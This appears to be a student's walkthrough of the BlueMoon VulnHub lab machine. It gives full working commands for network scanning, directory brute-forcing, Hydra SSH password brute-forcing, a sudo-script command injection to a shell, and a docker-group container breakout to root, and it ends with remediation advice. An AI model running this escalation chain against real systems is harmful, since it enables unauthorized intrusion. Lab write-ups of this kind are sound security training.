# VulnHub Walkthrough: BlueMoon

* **Name:** Allysha Maisarah Binti Zakaria
* **ID:** 52215226181
* **Group / Class:** L01-B01
* **Target Machine:** BlueMoon (VulnHub)
* **Target IP:** `192.168.0.18`

---

## Overview & Summary

**BlueMoon** is a beginner-to-intermediate boot-to-root vulnerable machine hosted on VulnHub. The objective of this lab is to enumerate the target network, uncover hidden web directories and credentials, gain an initial foothold via SSH, and escalate privileges horizontally (to user `jerry`) and vertically (to `root`) using sudo misconfigurations and Docker group privileges.

### Captured Flags
* **User 1 Flag (`robin`):** `Fl4g{u5er1r34ch3d5ucc355fully}`
* **User 2 Flag (`jerry`):** `Fl4g{Y0ur34ch3du53r25uc355ful1y}`
* **Root Flag (`root`):** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`

---

## Phase 1: Information Gathering & Enumeration

### 1. Network Discovery
First, we check our local network configuration and perform a ping sweep using **Nmap** to identify active hosts on the subnet and locate the target machine's IP address.

```bash
ifconfig
nmap -sn 192.168.0.0/24
```
* **Result:** The BlueMoon machine is discovered at `192.168.0.18`.
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/e7cddb8782d12ee2537c60ee3cc0f948f29e6a2b/Picture1.png)

### 2. Port & Service Scanning
Next, we run a full port scan with service version detection (`-sV -p-`) on the target IP to identify open ports and running services.

```bash
nmap -sV -p- 192.168.0.18
```
* **Open Ports Discovered:**
  * `21/tcp` — **FTP** (`vsftpd 3.0.3`)
  * `22/tcp` — **SSH** (`OpenSSH 7.9p1 Debian 10`)
  * `80/tcp` — **HTTP** (`Apache httpd 2.4.38`)
    
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/ea559d02e0ae3b14db27e3ec21d1f343c1845daa/Picture2.jpg)

### 3. Web Enumeration
Navigating to `192.168.0.18` displays a welcome page stating *"Are You Ready To Play With Me .....! THE GAME BEGINS"*. To uncover hidden paths, we run **Gobuster**:
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/ea559d02e0ae3b14db27e3ec21d1f343c1845daa/Picture3.jpg)

```bash
gobuster dir -u http://192.168.0.18 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```
* **Result:** Found `/hidden_text` (Status: `200`).
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/ea559d02e0ae3b14db27e3ec21d1f343c1845daa/Picture4.jpg)
* Navigating to `http://192.168.0.18/hidden_text` shows a maintenance page with a clickable **"Thank You ..."** link.
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/ea559d02e0ae3b14db27e3ec21d1f343c1845daa/Picture5.jpg)

* Clicking the link reveals a hidden QR code image (`http://192.168.0.18/.QR_C0d3.png`).
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/ea559d02e0ae3b14db27e3ec21d1f343c1845daa/Picture6.jpg)

### 4. Decoding the QR Code
Using an online QR decoder (`zxing.org`), we extract the hidden text inside `.QR_C0d3.png`:

* **Extracted FTP Credentials:**
  * **Username:** `userftp`
  * **Password:** `ftpp@ssword`
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/ea559d02e0ae3b14db27e3ec21d1f343c1845daa/Picture7.jpg)

---

## Phase 2: Gaining Access 

### 1. FTP Enumeration
Using the credentials found in the QR code, we log into the FTP server and download the available files:

```bash
ftp 192.168.0.18
# Login with userftp / ftpp@ssword
ftp> ls
ftp> get information.txt
ftp> get p_lists.txt
ftp> bye
```
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/ea559d02e0ae3b14db27e3ec21d1f343c1845daa/Picture8.jpg)

Inspecting the downloaded files on our local Kali machine:
```bash
cat information.txt
```
> *"Hello robin ...! I'm Already Told You About Your Password Weekness. I will give a Password list. you May Choose Anyone of The Password."*

This reveals a valid system username (`robin`) and a custom password wordlist (`p_lists.txt`).
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/ea559d02e0ae3b14db27e3ec21d1f343c1845daa/Picture9.jpg)
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/c7fdae0898534e8a0f9231539981464a7cc1c801/Picture10.jpg)

### 2. SSH Brute-Force Attack
We use **Hydra** to brute-force the SSH login for the user `robin` using `p_lists.txt`:

```bash
hydra -l robin -P p_lists.txt ssh://192.168.0.18
```
* **Valid Credentials Found:**
  * **Username:** `robin`
  * **Password:** `k4rv3ndh4nh4ck3r`
 ![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/c7fdae0898534e8a0f9231539981464a7cc1c801/Picture11.jpg)

### 3. SSH Login & User-1 Flag
We connect to the target via SSH and retrieve the first flag from `robin`'s home directory:

```bash
ssh robin@192.168.0.18
whoami
ls -al
cat user1.txt
```
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/c7fdae0898534e8a0f9231539981464a7cc1c801/Picture12.jpg)
* **Flag 1:** `Fl4g{u5er1r34ch3d5ucc355fully}`
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/c7fdae0898534e8a0f9231539981464a7cc1c801/Picture13.jpg)

---

## Phase 3: Privilege Escalation

### 1. Horizontal Escalation (`robin` $\rightarrow$ `jerry`)
Checking `sudo` permissions for `robin` reveals that we can execute a script owned by `jerry` without a password:

```bash
sudo -l
```
* **Output:** `(jerry) NOPASSWD: /home/robin/project/feedback.sh`
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/c7fdae0898534e8a0f9231539981464a7cc1c801/Picture14.jpg)

Inspecting and running the script as `jerry` allows command injection when prompted for feedback. By inputting `/bin/bash`, we spawn a shell as `jerry`:

```bash
sudo -u jerry /home/robin/project/feedback.sh
# Enter Your Name : jerry
# Enter You FeedBack About This Target Machine : /bin/bash
```

We navigate to `jerry`'s home directory to capture the second flag and upgrade our shell:

```bash
whoami
cd /home/jerry
cat user2.txt
python -c 'import pty; pty.spawn("/bin/bash")'
```
* **Flag 2:** `Fl4g{Y0ur34ch3du53r25uc355ful1y}`
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/c7fdae0898534e8a0f9231539981464a7cc1c801/Picture15.jpg)

### 2. Vertical Escalation (`jerry` $\rightarrow$ `root`)
Checking `jerry`'s group memberships reveals that `jerry` belongs to the `docker` group:

```bash
id
# uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)
docker image ls
```
* **Vulnerability:** Users in the `docker` group can mount the host's root filesystem (`/`) into a container (such as the available `alpine` image) and access the host machine as `root`.

We execute the container breakout command to mount the host root directory to `/mnt` and invoke `chroot`:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

Now running as `root` (`uid=0`), we navigate to `/root` and capture the final flag:

```bash
id
cd /root
ls -al
cat root.txt
```
* **Root Flag:** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/c7fdae0898534e8a0f9231539981464a7cc1c801/Picture16.jpg)
![image alt](https://github.com/sharah02/Vulnerable-Machine-Bluemoon/blob/c7fdae0898534e8a0f9231539981464a7cc1c801/Picture17.jpg)

---

## Security Takeaways & Remediation

1. **Avoid Hardcoded Credentials & Hidden Files:** Using FTP credentials in a QR code that is kept on a web server results in an unauthorized access to the website. Remove any sensitive files that may be found in the web directories.
2. **Enforce Strong Password Policies:** The user `robin` had a weak password that was found in a wordlist. Enforce strong password policy and rate-limited SSH.
3. **Sanitize Script Inputs:** The script `feedback.sh` ran user input without sanitizing it and thus, allowed for execution of arbitrary shell commands (`/bin/bash`).
4. **Restrict Docker Group Access:** Users in `docker` group have root-level access. Give Docker access to only fully-trusted administrators.
